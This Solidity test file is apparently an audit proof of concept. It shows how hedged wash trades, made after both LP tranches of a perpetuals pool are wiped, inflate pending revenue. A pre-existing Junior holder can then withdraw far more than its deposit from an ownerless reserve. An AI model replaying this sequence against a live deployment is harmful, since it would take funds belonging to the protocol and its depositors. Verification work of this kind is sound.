
// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";

/// @notice Verification PoC: with both stored tranche principals at zero, gross losing-trader receipts accumulate in
///         `pendingTradingRevenueAssets` while the paired winner's payout is never netted against it. The next
///         reconciliation reserves the gross bucket ahead of `unassignedAssets`, writes the ownerless reserve down,
///         and credits the bucket to Junior, which a pre-existing Junior holder then withdraws.
contract PocTest is BasePerpTest {

    address private constant SENIOR_LP = address(0x5E1102);
    address private constant INCUMBENT = address(0xA11CE);
    address private constant ATTACKER = address(0xB0B);
    address private constant CAROL = address(0xCA201);
    address private constant WIPER = address(0x3199);
    address private constant HEDGE_LONG = address(0x1001);
    address private constant HEDGE_SHORT = address(0x1002);

    uint256 private constant P_HIGH = 1e8; // $1.00
    uint256 private constant P_LOW = 95_000_000; // $0.95
    uint256 private constant RECAP = 980_000e6;
    uint256 private constant HEDGE_SIZE = 300_000e18;
    uint256 private constant HEDGE_MARGIN = 40_000e6;
    uint256 private constant CYCLES = 10;

    function _riskParams() internal pure override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 0.01e18,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function _initialSeniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function setUp() public override {
        super.setUp();
        _setSeniorCapacity(40_000_000e6, 8000);
        vm.warp(SETUP_TIMESTAMP);
    }

    function test_pending_revenue_booked_gross_of_trader_payouts_Poc_GrossPendingRevenueDivertsUnassignedToJunior() public {
        // ---- LP funding: Junior seed 1k + attacker 5k + incumbent 4k + Carol 1k; Senior seed 1k + 9k.
        uint256 attackerShares = _fundJuniorDelayed(ATTACKER, 5_000e6);
        uint256 incumbentShares = _fundJuniorDelayed(INCUMBENT, 4_000e6);
        uint256 carolShares = _fundJuniorDelayed(CAROL, 1_000e6);
        _fundSenior(SENIOR_LP, 9_000e6);

        // ---- Documented owner recapitalization while Senior is unimpaired: surplus parks in unassignedAssets.
        _finishAsyncCooldown(CAROL);
        vm.prank(CAROL);
        uint256 carolEpoch = juniorVault.requestRedeem(carolShares, CAROL, CAROL);
        settlementToken.mint(address(this), RECAP);
        settlementToken.approve(address(engine), RECAP);
        engine.recapitalizePool(RECAP);
        vm.warp(pool.lpEpochStart(carolEpoch));
        router.settleLpEpoch(_mockPythUpdateData(P_HIGH));
        uint256 carolClaimable = juniorVault.claimableRedeemRequest(carolEpoch, CAROL);
        vm.prank(CAROL);
        juniorVault.claimRedeem(carolEpoch, carolClaimable, CAROL, CAROL);
        assertEq(pool.unassignedAssets(), RECAP, "recap surplus parked as unassigned");

        // ---- An ordinary realized trader gain slightly above total LP principal wipes both tranches.
        _fundTrader(WIPER, 60_000e6);
        vm.prank(WIPER);
        uint64 id = router.commitOrder(CfdTypes.Side.LONG, 400_000e18, 40_000e6, 0, false);
        router.executeOrder(id, _mockPythUpdateData(P_HIGH));
        vm.prank(WIPER);
        id = router.commitOrder(CfdTypes.Side.LONG, 400_000e18, 0, 0, true);
        router.executeOrder(id, _mockPythUpdateData(94_000_000));

        // A full-balance zero-value Junior redemption persists the loss reconciliation (refund counts as progress).
        _finishAsyncCooldown(INCUMBENT);
        vm.prank(INCUMBENT);
        uint256 wipeEpoch = juniorVault.requestRedeem(incumbentShares, INCUMBENT, INCUMBENT);
        vm.warp(pool.lpEpochStart(wipeEpoch));
        router.settleLpEpoch(_mockPythUpdateData(P_HIGH));
        vm.prank(INCUMBENT);
        juniorVault.claimRedeemRefund(wipeEpoch, INCUMBENT, INCUMBENT);

        assertEq(pool.seniorPrincipal(), 0, "senior wiped");
        assertEq(pool.juniorPrincipal(), 0, "junior wiped");
        assertGt(juniorVault.totalSupply(), 0, "junior shares survive");
        uint256 unassignedStart = pool.unassignedAssets();
        uint256 cashStart = pool.totalAssets();
        emit log_named_uint("unassigned after wipe", unassignedStart);
        emit log_named_uint("pool cash after wipe", cashStart);
        emit log_named_uint("senior HWM", pool.seniorHighWaterMark());
        assertEq(pool.pendingTradingRevenueAssets(), 0, "no pending revenue yet");

        // ---- Hedged wash cycles: open LONG + SHORT, close loser first then winner. No LP settlement in between.
        _fundTrader(HEDGE_LONG, 200_000e6);
        _fundTrader(HEDGE_SHORT, 200_000e6);
        uint256 traderFundsStart = clearinghouse.balanceAssets(HEDGE_LONG) + clearinghouse.balanceAssets(HEDGE_SHORT);
        uint256 openPrice = P_HIGH;
        for (uint256 i; i < CYCLES; ++i) {
            uint256 closePrice = openPrice == P_HIGH ? P_LOW : P_HIGH;
            _trade(HEDGE_LONG, CfdTypes.Side.LONG, HEDGE_MARGIN, false, openPrice);
            _trade(HEDGE_SHORT, CfdTypes.Side.SHORT, HEDGE_MARGIN, false, openPrice);
            // Price falls -> LONG wins / SHORT loses; price rises -> SHORT wins / LONG loses.
            bool longWins = closePrice < openPrice;
            if (longWins) {
                _trade(HEDGE_SHORT, CfdTypes.Side.SHORT, 0, true, closePrice);
                _trade(HEDGE_LONG, CfdTypes.Side.LONG, 0, true, closePrice);
            } else {
                _trade(HEDGE_LONG, CfdTypes.Side.LONG, 0, true, closePrice);
                _trade(HEDGE_SHORT, CfdTypes.Side.SHORT, 0, true, closePrice);
            }
            openPrice = closePrice;
        }
        uint256 traderFundsEnd = clearinghouse.balanceAssets(HEDGE_LONG) + clearinghouse.balanceAssets(HEDGE_SHORT);

        uint256 cashEnd = pool.totalAssets();
        uint256 pending = pool.pendingTradingRevenueAssets();
        emit log_named_uint("pool cash after wash cycles", cashEnd);
        emit log_named_uint("pending trading revenue", pending);
        emit log_named_uint("stored unassigned (unchanged until reconcile)", pool.unassignedAssets());
        emit log_named_uint("aggregate hedge trader cost", traderFundsStart - traderFundsEnd);
        assertEq(pool.seniorPrincipal() + pool.juniorPrincipal(), 0, "principals still zero");
        assertGe(cashEnd, cashStart, "pool cash did not decrease: net trading result is a small LP gain");
        uint256 netCashGain = cashEnd - cashStart;
        assertGt(pending, 10 * netCashGain, "pending revenue far exceeds the real net cash gain");

        // ---- Attacker exits its pre-existing Junior shares through a normal permissionless settlement.
        _finishAsyncCooldown(ATTACKER);
        vm.prank(ATTACKER);
        uint256 exitEpoch = juniorVault.requestRedeem(attackerShares, ATTACKER, ATTACKER);
        vm.warp(pool.lpEpochStart(exitEpoch));
        router.settleLpEpoch(_mockPythUpdateData(openPrice));
        uint256 claimable = juniorVault.claimableRedeemRequest(exitEpoch, ATTACKER);
        uint256 payout;
        if (claimable > 0) {
            vm.prank(ATTACKER);
            payout = juniorVault.claimRedeem(exitEpoch, claimable, ATTACKER, ATTACKER);
        }

        uint256 unassignedEnd = pool.unassignedAssets();
        emit log_named_uint("unassigned after settlement", unassignedEnd);
        emit log_named_uint("reserve write-down", unassignedStart - unassignedEnd);
        emit log_named_uint("senior principal after", pool.seniorPrincipal());
        emit log_named_uint("junior principal after", pool.juniorPrincipal());
        emit log_named_uint("pending revenue after", pool.pendingTradingRevenueAssets());
        emit log_named_uint("attacker claimable shares", claimable);
        emit log_named_uint("attacker USDG payout (5k historical deposit)", payout);

        // Correct net ledger: pool cash rose by `netCashGain`, so the ownerless reserve should be untouched.
        assertLt(unassignedEnd, unassignedStart - 50_000e6, "reserve written down by >50k despite net cash gain");
        assertGt(payout, 20_000e6, "attacker withdraws far more than its 5k contribution");
    }

    function _trade(
        address trader,
        CfdTypes.Side side,
        uint256 margin,
        bool isClose,
        uint256 price
    ) private {
        vm.prank(trader);
        uint64 orderId = router.commitOrder(side, HEDGE_SIZE, margin, 0, isClose);
        router.executeOrder(orderId, _mockPythUpdateData(price));
        (uint256 size,,,,,,) = engine.positions(trader);
        assertEq(size, isClose ? 0 : HEDGE_SIZE, "order executed");
    }

    function _finishAsyncCooldown(
        address owner
    ) private {
        uint256 unlock = juniorVault.lastDepositTime(owner) + juniorVault.DEPOSIT_COOLDOWN();
        if (block.timestamp <= unlock) {
            vm.warp(unlock + 1);
        }
    }

}
